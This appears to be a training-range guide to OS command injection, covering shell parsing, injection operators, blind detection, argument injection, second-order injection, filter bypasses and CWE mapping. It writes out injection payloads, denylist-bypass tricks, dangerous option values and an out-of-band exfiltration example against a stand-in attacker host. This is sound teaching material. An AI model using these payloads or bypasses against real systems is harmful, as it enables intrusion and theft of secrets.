# OS command injection fundamentals

This guide explains the mechanics behind every lab in the range: how a shell turns a string into
processes, why concatenating input into that string is dangerous, how the injection classes differ, and how
the CWE taxonomy describes them.

## 1. How a command line becomes processes

Application code reaches the operating system in one of two ways:

| API style | Examples | Who parses the command line |
|---|---|---|
| **Through a shell** | `system()`, `popen()`, Python `subprocess.run(cmd, shell=True)` / `os.system`, PHP `shell_exec`/`exec`/backticks, Node `child_process.exec`, Java `Runtime.exec(new String[]{"sh","-c",cmd})` | `/bin/sh -c "<string>"` (POSIX) or `cmd.exe /c "<string>"` (Windows) |
| **Directly** | `execve()`, Python `subprocess.run([...])`, Node `execFile`/`spawn` without `shell`, Java `ProcessBuilder(list)` | nobody: the program receives the argument vector as given |

When a shell is involved, the **shell grammar** applies to the whole string. A POSIX shell reads it roughly
like this:

1. **Tokenise** into words and operators. Operators include `;`, `&`, `&&`, `||`, `|`, `(`, `)`, newline,
   and the redirections `<`, `>`, `>>`, `2>&1`, `<<`.
2. **Expand** each word: parameter expansion (`$VAR`, `${VAR}`), command substitution (`$(…)`, `` `…` ``),
   arithmetic (`$((…))`), then **field splitting** on `$IFS`, **pathname expansion** (`*`, `?`, `[…]`), and
   finally **quote removal**.
3. **Execute** each simple command, wiring up pipes and redirections, in the order the operators define.

Every one of those steps acts on characters that came from the user if the application concatenated
them into the string. That is OS command injection (**CWE-78**).

## 2. The injection toolbox (POSIX shells)

| Goal | Syntax | Example appended to a host name |
|---|---|---|
| Run a second command | `;` or newline | `127.0.0.1; id` · `127.0.0.1%0aid` |
| Run if the first succeeds / fails | `&&` / <code>&#124;&#124;</code> | `127.0.0.1 && id` · <code>bad &#124;&#124; id</code> |
| Run in the background | `&` | `127.0.0.1 & id` |
| Pipe | <code>&#124;</code> | <code>127.0.0.1 &#124; id</code> |
| Substitute output into the command | `$(…)`, `` `…` `` | `$(id)` · `` `id` `` |
| Redirect output to a file | `>`, `>>` | `127.0.0.1; id > /tmp/x` |
| Neutralise the rest of the line | `#` (comment, at the start of a word) | `127.0.0.1; id #` |
| Whitespace without a space | `${IFS}`, tab, `{a,b}` (Bash only) | `id${IFS}-u` |

### Quoting contexts

Where the input lands changes what you need:

| Context in the command | Breaking out | Still active without breaking out |
|---|---|---|
| unquoted: `ping {x}` | not needed | everything |
| double quotes: `nslookup "{x}"` | `"` | `$(…)`, `` `…` ``, `$VAR`, `\` escapes (Lab 2, Lab 5) |
| single quotes: `--title '{x}'` | `'` | nothing (Lab 4, Lab 8) |
| `$'…'` (Bash, BusyBox ash) | `'` | backslash escapes |

Inside single quotes nothing is special, so the only move is to close the quote with `'`. That is why
`shlex.quote()` (which uses single quotes and escapes embedded `'` as `'"'"'`) is the correct way to
quote a value for a POSIX shell, if a shell is unavoidable.

## 3. Detecting injection

### Visible output (Labs 1, 2, 12)

The application returns the command's output. Inject a harmless command (`id`, `whoami`, `echo
marker-$((6*7))`) and look for its result. Arithmetic expansion is a good probe: `42` can only appear
if a shell evaluated `$((6*7))`.

### Blind injection (Labs 3, 4, 9, 10)

The command runs but its output never comes back. Useful signals:

* **Time:** `sleep 5`, or `ping -c 6 127.0.0.1` where `sleep` is missing. Compare against a baseline and repeat
  with a different duration to rule out noise. In the range every command is killed after a bounded timeout
  (10–20 s per operation), so delays are capped.
* **Boolean / exit status:** when the application reflects success or failure (*Reachable*, *Succeeded*),
  `cond && true || false` turns any condition into one bit: `test -f /etc/passwd`, `[ "$(id -u)" = 0 ]`,
  `grep -q x file`.
* **Output redirection:** write output somewhere the application later serves (Lab 4): a report archive,
  an upload folder, a static directory, a log the UI displays.
* **Out-of-band:** DNS or HTTP callbacks (`nslookup $(whoami).attacker.example`). **Not available in this
  range on purpose**, because workers have no external network and no external DNS. In real assessments this is
  often the most reliable channel.
* **Asynchronous / conditional:** when execution happens in a background job (Lab 9), the signal shows up
  later in job state or duration. Keep the original command line valid, or the job status gives you away.

## 4. Argument injection is different (Labs 6, 7)

When an application calls a program **without a shell**, `;`, `|`, `$(…)` and quotes are plain characters
in an argument. The attack surface moves to the program's own option parser:

* A value that starts with `-` can become an **option**: `tar` file names `--checkpoint-action=exec=…`,
  an `ssh` host `-oProxyCommand=…`, a `git` URL `--upload-pack=…`, a `curl` URL `-o/var/www/x`, a `zip`
  output name `-TT=…`.
* If the code builds an argument vector by **splitting a string** (`cmd.split()`, Java
  `Runtime.exec(String)`), whitespace in the input creates **new arguments** (argument boundary
  manipulation).

This is **CWE-88** (argument injection). Many dangerous options ultimately start a shell themselves (zip's
`-TT` uses `system()`, tar's `exec=` uses `/bin/sh -c`, ssh's ProxyCommand uses the user's shell), so the
impact is the same as CWE-78.

Defences: build the vector element by element, put `--` before positional arguments, prefix relative
names with `./`, allowlist values, and prefer native libraries.

## 5. Second-order injection (Labs 8, 9)

Input is stored safely in one request and used unsafely in a later one, often by a different component
(a scheduler, a report job, a maintenance script). Typical sources are saved filters, job definitions,
templates, display names, hostnames in an inventory and file names. Two mistakes make it possible:

1. **Validation at input time for a different purpose** ("it is a valid regex", "it starts like a host
   name"), and
2. **Trusting stored data** at the point of use.

Validate and encode **where the data is used**, for that sink's grammar.

## 6. Filters and why they fail

| Filter | Bypass seen in the range |
|---|---|
| Block <code>; &amp; &#124;</code> | `$(…)` inside double quotes (Lab 2); newline (Lab 11) |
| Block `$` and backticks | close the single quote and use `;` and `>` (Lab 4) |
| Block whitespace | `${IFS}` (Labs 11, 12), Bash brace expansion `{cmd,arg}` (Lab 10) |
| Block words (`cat`, `env`, …) | quote removal `pr''intenv`, backslashes `e\nv`, globbing `/usr/bin/print?nv` (Lab 12) |
| Block `;` and <code>&#124;</code> on Windows | cmd.exe uses `&` (Lab 13) |
| Unanchored regex | everything after the matching prefix (Lab 9) |

A denylist must model the full grammar of the shell that will actually run the command, on every
platform, including future versions. An allowlist only has to describe valid input. That is why every
secure implementation here uses allowlists **and** removes the shell.

## 7. CWE mapping

| CWE | Name | Where it applies |
|---|---|---|
| **CWE-78** | Improper Neutralization of Special Elements used in an OS Command ("OS Command Injection") | primary classification of every lab: user input changes which OS commands run |
| **CWE-77** | Improper Neutralization of Special Elements used in a Command ("Command Injection") | parent of CWE-78; tagged where an explicit neutralisation step (denylist, quoting, filter) exists and fails: Labs 2, 10, 11, 12, 13 |
| **CWE-88** | Improper Neutralization of Argument Delimiters in a Command ("Argument Injection") | Labs 6 and 7: no shell at the application level, the flaw is in argument construction |
| CWE-526 | Cleartext Storage of Sensitive Information in an Environment Variable | Lab 12: the token leaked through the child environment |

## 8. Impact

Code execution as the service account typically leads to: reading configuration and secrets (Labs 2 and 12
show this), tampering with files the application serves (Lab 4), pivoting to internal systems the server
can reach, persistence through scheduled jobs, and denial of service. Least privilege, network
segmentation and read-only filesystems limit the blast radius. They are not fixes, but they are why the
range's workers are built the way they are.

Continue with [linux-shell-behavior.md](linux-shell-behavior.md), [windows-command-injection.md](windows-command-injection.md)
and [remediation.md](remediation.md).
